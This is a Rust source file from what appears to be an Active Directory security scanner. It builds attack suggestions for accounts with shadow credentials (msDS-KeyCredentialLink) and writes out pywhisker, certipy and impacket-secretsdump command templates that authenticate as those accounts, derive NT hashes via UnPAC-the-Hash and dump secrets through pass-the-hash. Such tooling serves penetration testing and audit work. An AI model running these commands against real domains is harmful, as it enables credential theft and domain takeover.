use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // Shadow credentials: attacker-written msDS-KeyCredentialLink entries
    if !result.shadow_cred_accounts.is_empty() {
        let first = sh_quote(&result.shadow_cred_accounts[0]);
        suggestions.push(AttackSuggestion {
            id:       "shadow-creds",
            title:    "Shadow credentials (msDS-KeyCredentialLink) set on account",
            severity: "CRITICAL",
            tool:     "pywhisker / certipy",
            command:  format!(
                "# Authenticate using shadow credential (request TGT via PKINIT):\npython3 pywhisker.py -d {domain} -u <user> -p <pass> --target {target} --action auth\n\
                 # Or via certipy:\ncertipy shadow auto -username {target}@{domain} -password <pass> -account {target}",
                domain = domain, target = first
            ),
            why:      format!(
                "{} account(s) have msDS-KeyCredentialLink set - if attacker-written, allows PKINIT auth as that account without knowing password",
                result.shadow_cred_accounts.len()
            ),
        });

        // Follow-up: UnPAC-the-Hash via PKINIT -> extract NT hash without cracking
        suggestions.push(AttackSuggestion {
            id:       "unpac-the-hash",
            title:    "UnPAC-the-Hash: derive NT hash from PKINIT TGT (no cracking needed)",
            severity: "HIGH",
            tool:     "certipy / PKINITtools",
            command:  format!(
                "# Step 1: Get TGT via PKINIT with the .pfx cert from shadow creds:\ncertipy auth -pfx {target}.pfx -dc-ip {dc} -username {target} -domain {domain}\n\
                 # This prints the NT hash from the AS-REP - use directly for PTH:\nimpacket-secretsdump -hashes 'aad3b435b51404eeaad3b435b51404ee:<NT_HASH>' '{domain}/{target}@{dc}'",
                target = first, dc = dc, domain = domain
            ),
            why: "PKINIT returns PA-PK-AS-REP with EncryptedKeyPack - certipy/PKINITtools can derive the account's NT hash directly, enabling PTH without password cracking".to_string(),
        });
    }
}
